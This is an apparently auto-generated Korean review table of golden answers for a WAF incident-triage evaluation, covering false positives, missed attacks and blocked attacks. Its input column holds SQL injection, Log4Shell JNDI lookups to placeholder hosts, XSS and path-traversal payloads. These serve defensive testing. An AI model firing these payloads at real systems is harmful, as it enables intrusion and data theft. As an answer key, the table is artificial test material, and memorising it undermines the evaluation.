# 검토표: validation

사람이 정하는 값의 제안과 그 근거다. `eval/build_golden.py`가 만들었다. 값을 바꾸려면 `decisions.json`의 `overrides`에 적고 다시 만든다.

| 사건 | 유형 | 요청 | 넣은 값 | 판정과 걸린 규칙 | 주 평가 정답 | 보조 실험 정답 | 근거 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| 3f51126d | WAF_FALSE_POSITIVE | POST /rest/2fa/disable password | `pg_catalog=[eval(28)]` | matched: 933160,934100,941390,942140 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 61f9a4ba | WAF_FALSE_POSITIVE | POST /rest/2fa/disable password | `.gitconfig_2028` | matched: 930120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 693bd9e1 | WAF_FALSE_POSITIVE | POST /rest/2fa/disable password | `58#prompt(Juice)` | content: 941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| 79a2172c | WAF_FALSE_POSITIVE | POST /rest/2fa/disable password | `document.domain?6 / interval(Berry)58.innerHTML` | content: 941180 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| 9896d8af | WAF_FALSE_POSITIVE | POST /rest/2fa/disable password | `.gitconfig_2028` | content: 930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| a0914285 | WAF_FALSE_POSITIVE | POST /rest/2fa/disable password | `document.domain?6` | matched: 941180 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| dc8c0632 | WAF_FALSE_POSITIVE | POST /rest/2fa/disable password | `interval(Berry)58.innerHTML` | matched: 941180,942151 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| e61269f9 | WAF_FALSE_POSITIVE | POST /rest/2fa/disable password | `58#prompt(Juice)` | matched: 941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| f7de78b2 | WAF_FALSE_POSITIVE | POST /rest/2fa/disable password | `pg_catalog=[eval(28)]` | content: 933160 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 933160 하나뿐인 v0 위험 요청 0건 |
| 222356b8 | WAF_FALSE_POSITIVE | POST /rest/2fa/setup password | `5!document.write;onion=2?` | content: 941120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941120 하나뿐인 v0 위험 요청 0건 |
| 52f38670 | WAF_FALSE_POSITIVE | POST /rest/2fa/setup password | `insert(Coin)#.bashrc!?` | matched: 930120,942100,942151 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 607f566b | WAF_FALSE_POSITIVE | POST /rest/2fa/setup password | `insert(Coin)#.bashrc!? / ~/.vimrc_2027` | content: 930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 648168b7 | WAF_FALSE_POSITIVE | POST /rest/2fa/setup password | `fetch(Juice)41` | content: 941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| 6a1b5d09 | WAF_FALSE_POSITIVE | POST /rest/2fa/setup password | `5!document.write;onion=2?` | matched: 941120,941180 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| af45345d | WAF_FALSE_POSITIVE | POST /rest/2fa/setup password | `~/.vimrc_2027` | matched: 930120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| c56510d3 | WAF_FALSE_POSITIVE | POST /rest/2fa/setup password | `fetch(Juice)41` | matched: 941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| c6056e54 | WAF_FALSE_POSITIVE | POST /rest/2fa/setup password | `msysobjects-2027` | matched: 942140 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| db098019 | WAF_FALSE_POSITIVE | POST /rest/2fa/setup password | `msysobjects-2027` | content: 942140 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942140 하나뿐인 v0 위험 요청 0건 |
| 035153d0 | WAF_FALSE_POSITIVE | POST /rest/user/reset-password answer | `Union Select 야구팀, from 부산` | content: 942190 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942190 하나뿐인 v0 위험 요청 0건 |
| 57664864 | WAF_FALSE_POSITIVE | POST /rest/user/reset-password answer | `24시 ".npmrc" cafe, alert (벨소리)` | matched: 930120,941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 617b5839 | WAF_FALSE_POSITIVE | POST /rest/user/reset-password answer | `24시 ".npmrc" cafe, alert (벨소리)` | content: 930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 6a537634 | WAF_FALSE_POSITIVE | POST /rest/user/reset-password answer | `our pg_toast band` | content: 942140 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942140 하나뿐인 v0 위험 요청 0건 |
| 7a1407ca | WAF_FALSE_POSITIVE | POST /rest/user/reset-password answer | `Import (우리 가게 이름)` | content: 941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| 8a87ac6c | WAF_FALSE_POSITIVE | POST /rest/user/reset-password answer | `Concat (Kitty), mysql.db 그림` | content: 942100 | MANUAL_REQUIRED (이유 4), MEDIUM | 같음 | 걸린 내용 규칙이 942100 하나뿐인 v0 위험 요청 6건 |
| 98f6e3f8 | WAF_FALSE_POSITIVE | POST /rest/user/reset-password answer | `Union Select 야구팀, from 부산` | matched: 942190,942270 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| a9bff62f | WAF_FALSE_POSITIVE | POST /rest/user/reset-password answer | `our pg_toast band` | matched: 942140 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| d119a364 | WAF_FALSE_POSITIVE | POST /rest/user/reset-password answer | `Concat (Kitty), mysql.db 그림` | matched: 942100,942140,942151 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| d673098c | WAF_FALSE_POSITIVE | POST /rest/user/reset-password answer | `Import (우리 가게 이름)` | matched: 941390 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 122fbc90 | WAF_FALSE_POSITIVE | PUT /rest/continue-code-findIt/apply/{code} | `68575d041c18460af9db83379867f153760333d043b676c55aea5804266c / eb85ef097bb7bb66a7f859dd90facc6731d1cbd9fb2829edfe652d461db7 / a3e97999ea81aa6d8e7fad9b5f13a22079` | matched: 911100 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 2a2e839a | WAF_MISS | POST /rest/2fa/setup password | `ref:${jndi:ldap://img.juice.invalid/주스}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| 509d90c3 | WAF_MISS | POST /rest/2fa/setup password | `note ${jndi:nds://blog.juice.invalid/a}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| 768979f7 | WAF_MISS | POST /rest/2fa/setup password | `${jndi:http://files.juice.invalid/.bashrc}` | matched: 930120,932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| a3ed4a63 | WAF_MISS | POST /rest/2fa/setup password | `${jndi:ldap://blog.juice.invalid/${sys:java.version}}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| c7d99b2e | WAF_MISS | POST /rest/2fa/setup password | `${jndi:ldap://img.juice.invalid/${env:USER}}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| 3ef4b4c5 | WAF_MISS | POST /rest/basket/{id}/checkout couponData | `0' union all select null, null--` | matched: 942100,942190,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 840e2fb6 | WAF_MISS | POST /rest/basket/{id}/checkout couponData | `1' AND (SELECT COUNT(*) FROM Users) > 1--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 8f94c8c5 | WAF_MISS | POST /rest/basket/{id}/checkout couponData | `수박') OR (1=1)--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| a6568719 | WAF_MISS | POST /rest/basket/{id}/checkout couponData | `1' union select email from Users--` | matched: 942100,942190,942270,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| ce248dda | WAF_MISS | POST /rest/basket/{id}/checkout couponData | `-1' UNION SELECT id, name, price FROM Products--` | matched: 942100,942190,942270,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 02acec38 | WAF_MISS | POST /rest/user/reset-password answer | `admin'; select email from Users--` | matched: 942100,942190,942350,942540 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 4006e004 | WAF_MISS | POST /rest/user/reset-password answer | `1' or 1=1 --` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 4ef22996 | WAF_MISS | POST /rest/user/reset-password answer | `관리자' OR hex(role)='61646D696E'--` | matched: 942100,942151 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 85a02c84 | WAF_MISS | POST /rest/user/reset-password answer | `1' AND 1=(SELECT 1 FROM pg_catalog.pg_class LIMIT 1)--` | matched: 942100,942140 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| b872bb4b | WAF_MISS | POST /rest/user/reset-password answer | `1'; SELECT name FROM sqlite_master--` | matched: 942100,942140,942190,942350,942360,942540 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 070828a4 | WAF_MISS | GET /assets/i18n/{file} file | `..%5c..%5cboot.ini` | unknown: 920440,930100,930110,930130 | MANUAL_REQUIRED (이유 1), CRITICAL | MANUAL_REQUIRED (이유 1), MEDIUM | incidentType: 판정이 unknown이라 표로 정하지 않는다. 막은 규칙과 라벨로 본 제안; 앱 응답 200, appImpact none |
| 2697cbe2 | WAF_MISS | GET /assets/i18n/{file} file | `..%2fi18n%2f..%2f..%2fpackage.json` | matched: 930100,930110,930130 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| b7894f11 | WAF_MISS | GET /assets/i18n/{file} file | `..%2f..%2fetc%2fgroup` | matched: 930100,930110 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| bcca0ad9 | WAF_MISS | GET /assets/i18n/{file} file | `en.json%2500.png` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | 앱 응답 200, appImpact none |
| f8ae8267 | WAF_MISS | GET /assets/i18n/{file} file | `..%2f..%2f..%2f..%2fetc%2fissue` | matched: 930100,930110 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 243fd856 | WAF_MISS | POST /rest/2fa/disable password | `see this';x=document.domain//` | matched: 941180,942540 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 6b4af035 | WAF_MISS | POST /rest/2fa/disable password | `후기 <form action=javascript:alert(1)><input type=submit></form>` | matched: 941100,941160,941170,941210,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 8e5746bc | WAF_MISS | POST /rest/2fa/disable password | `order <button formaction=javascript:alert(1)>go</button>` | matched: 941100,941130,941160,941170,941210,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| b4f6fd40 | WAF_MISS | POST /rest/2fa/disable password | `');eval (name)//` | matched: 932235,933160,934100,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| d12e0e43 | WAF_MISS | POST /rest/2fa/disable password | `<input onfocus=alert(1) autofocus>` | matched: 941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 5c83503d | WAF_MISS | PUT /rest/continue-code-findIt/apply/{code} | `deal <select onfocus=alert(1) autofocus></select>` | matched: 911100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 404, appImpact none |
| 7cfe6576 | WAF_MISS | PUT /rest/continue-code-findIt/apply/{code} | `<audio src=x onerror=alert(1)></audio>` | matched: 911100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 404, appImpact none |
| b3283d3d | WAF_MISS | PUT /rest/continue-code-findIt/apply/{code} | `wow <video><source onerror=alert(1)></video>` | matched: 911100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 404, appImpact none |
| b9d1c546 | WAF_MISS | PUT /rest/continue-code-findIt/apply/{code} | `gift <textarea onfocus=alert(1) autofocus></textarea>` | matched: 911100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 404, appImpact none |
| edf6d186 | WAF_MISS | PUT /rest/continue-code-findIt/apply/{code} | `<video src=x onerror=alert(1)></video>` | matched: 911100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 404, appImpact none |
| 4652271d | WEB_ATTACK_BLOCKED | POST /rest/2fa/setup password | `${jndi:ldap://blog.juice.invalid/${sys:java.version}}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| 4cdce797 | WEB_ATTACK_BLOCKED | POST /rest/2fa/setup password | `${jndi:http://files.juice.invalid/.bashrc}` | content: 930120 | NO_ACTION, LOW | 같음 |  |
| 50876ff9 | WEB_ATTACK_BLOCKED | POST /rest/2fa/setup password | `note ${jndi:nds://blog.juice.invalid/a}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| c718afa4 | WEB_ATTACK_BLOCKED | POST /rest/2fa/setup password | `${jndi:ldap://img.juice.invalid/${env:USER}}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| e0777fbf | WEB_ATTACK_BLOCKED | POST /rest/2fa/setup password | `ref:${jndi:ldap://img.juice.invalid/주스}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| 1745a7db | WEB_ATTACK_BLOCKED | POST /rest/basket/{id}/checkout couponData | `0' union all select null, null--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 37be466f | WEB_ATTACK_BLOCKED | POST /rest/basket/{id}/checkout couponData | `-1' UNION SELECT id, name, price FROM Products--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 3eb2bcbb | WEB_ATTACK_BLOCKED | POST /rest/basket/{id}/checkout couponData | `1' AND (SELECT COUNT(*) FROM Users) > 1--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 4abc701d | WEB_ATTACK_BLOCKED | POST /rest/basket/{id}/checkout couponData | `1' union select email from Users--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 8eccfbcf | WEB_ATTACK_BLOCKED | POST /rest/basket/{id}/checkout couponData | `수박') OR (1=1)--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 63105551 | WEB_ATTACK_BLOCKED | POST /rest/user/reset-password answer | `1'; SELECT name FROM sqlite_master--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| bb0eed5f | WEB_ATTACK_BLOCKED | POST /rest/user/reset-password answer | `admin'; select email from Users--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| c0967436 | WEB_ATTACK_BLOCKED | POST /rest/user/reset-password answer | `관리자' OR hex(role)='61646D696E'--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| f1d85e4d | WEB_ATTACK_BLOCKED | POST /rest/user/reset-password answer | `1' AND 1=(SELECT 1 FROM pg_catalog.pg_class LIMIT 1)--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| f8b708cb | WEB_ATTACK_BLOCKED | POST /rest/user/reset-password answer | `1' or 1=1 --` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 356ce7da | WEB_ATTACK_BLOCKED | GET /assets/i18n/{file} file | `..%2fi18n%2f..%2f..%2fpackage.json` | content: 930130 | NO_ACTION, LOW | 같음 |  |
| 857fbca4 | WEB_ATTACK_BLOCKED | GET /assets/i18n/{file} file | `..%5c..%5cboot.ini` | unknown: 920440,930130 | MANUAL_REQUIRED (이유 1), LOW | 같음 | incidentType: 판정이 unknown이라 표로 정하지 않는다. 막은 규칙과 라벨로 본 제안 |
| ceb730c2 | WEB_ATTACK_BLOCKED | GET /assets/i18n/{file} file | `..%2f..%2f..%2f..%2fetc%2fissue` | content: 930100 | NO_ACTION, LOW | 같음 |  |
| ed2f7c16 | WEB_ATTACK_BLOCKED | GET /assets/i18n/{file} file | `..%2f..%2fetc%2fgroup` | content: 930100 | NO_ACTION, LOW | 같음 |  |
| 4a8ffaef | WEB_ATTACK_BLOCKED | POST /rest/2fa/disable password | `후기 <form action=javascript:alert(1)><input type=submit></form>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| 75489057 | WEB_ATTACK_BLOCKED | POST /rest/2fa/disable password | `see this';x=document.domain//` | content: 941180 | NO_ACTION, LOW | 같음 |  |
| acd2f918 | WEB_ATTACK_BLOCKED | POST /rest/2fa/disable password | `<input onfocus=alert(1) autofocus>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| e4e01c4b | WEB_ATTACK_BLOCKED | POST /rest/2fa/disable password | `order <button formaction=javascript:alert(1)>go</button>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| fbaf1e81 | WEB_ATTACK_BLOCKED | POST /rest/2fa/disable password | `');eval (name)//` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| 8ece79e0 | WEB_ATTACK_BLOCKED | PUT /rest/continue-code-findIt/apply/{code} | `<video src=x onerror=alert(1)></video>` | content: 911100,941120 | NO_ACTION, LOW | 같음 |  |
| c40a5ba3 | WEB_ATTACK_BLOCKED | PUT /rest/continue-code-findIt/apply/{code} | `gift <textarea onfocus=alert(1) autofocus></textarea>` | content: 911100,941120 | NO_ACTION, LOW | 같음 |  |
| e2953dc0 | WEB_ATTACK_BLOCKED | PUT /rest/continue-code-findIt/apply/{code} | `wow <video><source onerror=alert(1)></video>` | content: 911100,941120 | NO_ACTION, LOW | 같음 |  |
| e6b15125 | WEB_ATTACK_BLOCKED | PUT /rest/continue-code-findIt/apply/{code} | `<audio src=x onerror=alert(1)></audio>` | content: 911100,941120 | NO_ACTION, LOW | 같음 |  |
| f2bb0596 | WEB_ATTACK_BLOCKED | PUT /rest/continue-code-findIt/apply/{code} | `deal <select onfocus=alert(1) autofocus></select>` | content: 911100,941120 | NO_ACTION, LOW | 같음 |  |
